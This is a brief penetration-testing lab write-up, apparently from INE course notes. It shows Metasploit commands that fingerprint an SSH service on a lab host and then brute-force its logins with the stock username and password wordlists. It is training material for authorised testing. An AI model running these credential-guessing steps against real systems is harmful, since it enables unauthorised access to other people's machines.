# SSH Login

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine running an SSH service will be accessible at **demo.ine.local**.

**Objective:** Your task is to run the following auxiliary modules against the target:

* auxiliary/scanner/ssh/ssh\_version
* auxiliary/scanner/ssh/ssh\_login

The following username and password dictionary will be useful: - /usr/share/metasploit-framework/data/wordlists/common\_users.txt - /usr/share/metasploit-framework/data/wordlists/common\_passwords.txt

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework

## Writeup

```sh
use auxiliary/scanner/ssh/ssh_version
set rhosts demo.ine.local
run
```

<figure><img src="../../../../.gitbook/assets/image (140).png" alt=""><figcaption></figcaption></figure>

```sh
use auxiliary/scanner/ssh/ssh_login
set rhosts demo.ine.local
set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/common_passwords.txt
run
```

<figure><img src="../../../../.gitbook/assets/image (141).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../.gitbook/assets/image (142).png" alt=""><figcaption></figcaption></figure>
